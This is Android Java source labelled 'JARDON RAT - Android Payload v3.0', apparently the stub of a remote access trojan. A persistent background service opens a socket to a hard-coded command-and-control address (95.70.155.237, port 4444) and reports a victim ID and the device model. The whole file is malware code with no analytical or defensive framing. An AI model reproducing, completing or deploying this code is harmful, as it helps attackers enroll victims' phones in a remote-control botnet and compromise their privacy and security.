// JARDON RAT - Android Payload v3.0
// ID: ANDROID_20260329_210615_I1zgYLEx
// C2: 95.70.155.237:4444

public class MainService extends Service {
    private static final String C2_SERVER = "95.70.155.237";
    private static final int C2_PORT = 4444;
    private static final String VICTIM_ID = "ANDROID_20260329_210615_I1zgYLEx";
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // بدء الاتصال
        connectToC2();
        return START_STICKY;
    }
    
    private void connectToC2() {
        new Thread(() -> {
            try {
                Socket socket = new Socket(C2_SERVER, C2_PORT);
                PrintWriter out = new PrintWriter(socket.getOutputStream(), true);
                out.println(VICTIM_ID + "|Android|" + Build.MODEL);
                socket.close();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }
}
